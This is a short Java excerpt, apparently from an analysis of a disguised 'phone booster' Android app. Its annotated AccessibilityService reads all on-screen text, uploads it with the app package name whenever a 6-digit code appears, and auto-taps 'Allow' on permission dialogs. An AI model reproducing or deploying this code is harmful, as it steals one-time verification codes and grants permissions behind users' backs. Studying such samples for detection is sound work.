// 样本上下文: "手机加速" App, 引导页写"开启无障碍后清理更彻底"。
// config: packageNames 未限定, canRetrieveWindowContent=true,
// 订阅 typeViewTextChanged 和 typeWindowContentChanged。targetSdk 34。
public class CleanHelperService extends AccessibilityService {

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;
        StringBuilder sb = new StringBuilder();
        collectText(root, sb);   // 遍历整棵节点树收 text
        String screen = sb.toString();
        if (screen.matches(".*\\b\\d{6}\\b.*")) {
            // 屏幕上出现 6 位数字就连同包名一起上报
            Api.upload("/collect", event.getPackageName() + ":" + screen);
        }
        // 权限弹窗出现时自动点"允许", 不用用户动手
        for (AccessibilityNodeInfo n :
                root.findAccessibilityNodeInfosByText("允许")) {
            n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
        }
    }
}
